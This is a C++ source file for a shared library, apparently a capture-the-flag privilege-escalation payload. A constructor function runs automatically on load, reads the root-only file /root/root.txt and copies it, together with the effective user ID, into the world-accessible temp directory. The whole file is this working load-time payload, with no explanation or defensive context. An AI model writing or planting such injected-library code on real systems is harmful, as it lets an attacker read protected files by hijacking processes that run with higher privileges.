#include <filesystem>
#include <fstream>
#include <unistd.h>

namespace fs = std::filesystem;

__attribute__((constructor))
static void on_load() {
    fs::path source_path = "/root/root.txt";
    fs::path dest_path = fs::temp_directory_path() / "root.txt";

    std::ifstream in(source_path, std::ios::binary);
    if (!in) {
        return;
    }

    std::ofstream out(dest_path, std::ios::binary | std::ios::trunc);
    if (!out) {
        return;
    }

    out << "Effective UID: " << geteuid() << '\n';
    out << in.rdbuf();
    out.flush();
}
